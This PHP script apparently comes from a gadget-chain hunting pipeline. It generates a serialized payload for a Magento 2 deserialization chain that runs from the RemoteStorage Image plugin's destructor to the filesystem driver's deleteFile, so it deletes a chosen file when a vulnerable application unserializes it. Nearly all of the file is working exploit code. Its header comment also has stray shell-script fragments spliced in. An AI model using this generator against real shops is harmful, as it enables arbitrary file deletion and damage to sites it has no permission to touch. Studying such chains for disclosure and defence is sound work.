<?php
/**
 * PHP deserialization-chain payload generator
 * project: magento2  chain: fd-remotestorage-image
 * chain: FD-02: Magento\RemoteStorage\Plugin\Image::__destruct() -> Write::delete() -> Driver\File::deleteFile() set -u ROOT=$(cd "$(dirname "$0")/../.." && pwd) cd "$ROOT" \|\| exit 1 PHP=${EXH_PHP:-/data/phpggc-hunt/bin/php}
 *
 * Complete PHP source: stub classes + __props property-name order table rebuild the object graph;
 * hunt_ws() serializes with manifest semantics (enums not deduped, object handles deduped as r:n); output is byte-identical to the manifest payload.
 * usage: php gen_fd-remotestorage-image.php > payload.ser
 */

namespace Magento\RemoteStorage\Plugin {
#[\AllowDynamicProperties]
class Image {
    public $tmpDirectoryWrite;
    public $remoteDirectoryWrite;
    public $tmpFiles;
    public $isEnabled;
    public $ioFile;
    public $logger;
}
}

namespace Magento\Framework\Filesystem\Directory {
#[\AllowDynamicProperties]
class Write {
    public $path;
    public $fileFactory;
    public $driver;
    public $pathValidator;
    public $permissions;
}
}

namespace Magento\Framework\Filesystem\Driver {
#[\AllowDynamicProperties]
class File {
    public $scheme;
    public $stateful;
}
}

namespace {
define('HUNT_ENUM_DEDUP', false); // this chain: enums not deduped (repeated E:)
// no enums/internal-class objects in this chain; generation is fully standalone (framework not needed)

\ini_set('display_errors', 'stderr'); // errors to stderr; stdout carries only the payload

function setp($o, string $prop, $v): void {
    // 1) reflection write (works for internal classes / private props)
    foreach ([$o, "getParent"] as $_) {}
    try {
        $rp = new ReflectionProperty($o, $prop);
        $rp->setAccessible(true);
        $rp->setValue($o, $v);
        return;
    } catch (\Throwable $e) { }
    // 2) scoped closure (dynamic props)
    for ($c = new ReflectionClass($o); $c; $c = $c->getParentClass()) {
        try {
            Closure::bind(function () use ($o, $prop, $v) { $o->{$prop} = $v; }, $o, $c->getName())->__invoke();
            return;
        } catch (\Throwable $e) { }
    }
    // 3) direct assignment (when the internal class allows dynamic props)
    try { $o->{$prop} = $v; return; } catch (\Throwable $e) { }
    throw new RuntimeException("setp failed: " . get_class($o) . "::$prop");
}
class SOBJ { public $cn; public $props; public function __construct(string $c, array $p) { $this->cn = $c; $this->props = $p; } }
class DT { public $frag; public function __construct(string $f) { $this->frag = $f; } }
class EH { public $enum; public function __construct($e) { $this->enum = $e; } }
function enum_of($e) { return new EH($e); }
function hunt_ws($v, ?array &$seen = null, int &$n = 1): string {
    // manifest-semantics serialization: every value counted; enums emit full E: (not deduped); objects deduped by handle (second time r:n);
    // arrays always fully output; object properties follow the __props table (mangled names emitted as-is).
    if ($seen === null) $seen = [];
    $n++;
    if ($v === null) return 'N;';
    if (is_bool($v)) return $v ? 'b:1;' : 'b:0;';
    if (is_int($v)) return 'i:' . $v . ';';
    if (is_float($v) || is_string($v)) return serialize($v);
    if ($v instanceof DT) {
        $dk = 'dt:' . spl_object_id($v);
        if (isset($seen[$dk])) return 'r:' . $seen[$dk] . ';';
        $seen[$dk] = $n - 1;
        return $v->frag;
    }
    if ($v instanceof SOBJ) {
        // real-class wrapper: emit original manifest keys/values (unserialize maps them back onto real class props)
        $key = 'sobj:' . spl_object_id($v);
        if (isset($seen[$key])) return 'r:' . $seen[$key] . ';';
        $seen[$key] = $n - 1;
        $out = 'O:' . strlen($v->cn) . ':"' . $v->cn . '":' . count($v->props) . ':{';
        foreach ($v->props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    if ($v instanceof EH) {
        // enum wrapper: each payload node gets its own wrapper => full E:; r: refs share one wrapper => r:n
        $ek = 'eh:' . spl_object_id($v);
        if (isset($seen[$ek])) return 'r:' . $seen[$ek] . ';';
        $seen[$ek] = $n - 1;
        return serialize($v->enum);
    }
    if ($v instanceof \UnitEnum) return serialize($v);
    if (is_array($v)) {
        $out = 'a:' . count($v) . ':{';
        foreach ($v as $k => $val) $out .= serialize($k) . hunt_ws($val, $seen, $n);
        return $out . '}';
    }
    if (is_object($v)) {
        $key = spl_object_id($v);
        if (isset($seen[$key])) { return 'r:' . $seen[$key] . ';'; } // an r: occurrence itself takes a slot (already +1 on entry)
        $seen[$key] = $n - 1;
        if ($v instanceof \Serializable && !$v instanceof \UnitEnum) {
            $cn = get_class($v);
            if (!method_exists($cn, '__serialize')) {
                $data = $v->serialize();
                return 'C:' . strlen($cn) . ':"' . $cn . '":' . strlen($data) . ':{' . $data . '}';
            }
        }
        $cn = get_class($v);
        if (method_exists($cn, '__serialize') && !property_exists($v, '__props')) {
            // real-class __serialize: delegate to PHP native handling (incl. refs/enums)
            return serialize($v);
        }
        if (property_exists($v, '__props') && is_array($v->__props)) {
            $names = $v->__props;
            $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($names) . ':{';
            foreach ($names as $raw) {
                $sn = is_int($raw) ? 'p' . $raw : preg_replace('/[^A-Za-z0-9_]/', '_', preg_replace('/^\x00[^\x00]*\x00|^\x00\*\x00/', '', $raw));
                $val = $v->{$sn} ?? null;
                $out .= serialize($raw) . hunt_ws($val, $seen, $n);
            }
            return $out . '}';
        }
        $props = (array) $v;
        $out = 'O:' . strlen($cn) . ':"' . $cn . '":' . count($props) . ':{';
        foreach ($props as $pk => $pv) $out .= serialize($pk) . hunt_ws($pv, $seen, $n);
        return $out . '}';
    }
    throw new RuntimeException('hunt_ws: unsupported type');
}

// ---------- object graph construction ----------
$v1 = (new \ReflectionClass('Magento\\RemoteStorage\\Plugin\\Image'))->newInstanceWithoutConstructor();
$v1->__props = ["\x00Magento\\RemoteStorage\\Plugin\\Image\x00tmpDirectoryWrite", "\x00Magento\\RemoteStorage\\Plugin\\Image\x00remoteDirectoryWrite", "\x00Magento\\RemoteStorage\\Plugin\\Image\x00tmpFiles", "\x00Magento\\RemoteStorage\\Plugin\\Image\x00isEnabled", "\x00Magento\\RemoteStorage\\Plugin\\Image\x00ioFile", "\x00Magento\\RemoteStorage\\Plugin\\Image\x00logger"];
$v2 = (new \ReflectionClass('Magento\\Framework\\Filesystem\\Directory\\Write'))->newInstanceWithoutConstructor();
$v2->__props = ["\x00*\x00path", "\x00*\x00fileFactory", "\x00*\x00driver", "\x00Magento\\Framework\\Filesystem\\Directory\\Read\x00pathValidator", "\x00*\x00permissions"];
setp($v2, "path", "/");
setp($v2, "fileFactory", null);
$v5 = (new \ReflectionClass('Magento\\Framework\\Filesystem\\Driver\\File'))->newInstanceWithoutConstructor();
$v5->__props = ["\x00*\x00scheme", "\x00Magento\\Framework\\Filesystem\\Driver\\File\x00stateful"];
setp($v5, "scheme", "");
setp($v5, "stateful", false);
setp($v2, "driver", $v5);
setp($v2, "pathValidator", null);
setp($v2, "permissions", 511);
setp($v1, "tmpDirectoryWrite", $v2);
setp($v1, "remoteDirectoryWrite", null);
setp($v1, "tmpFiles", [0 => "/data/phpggc-hunt/projects/magento2/exh/work/fd-remotestorage-image.txt"]);
setp($v1, "isEnabled", null);
setp($v1, "ioFile", null);
setp($v1, "logger", null);

echo hunt_ws($v1);
}
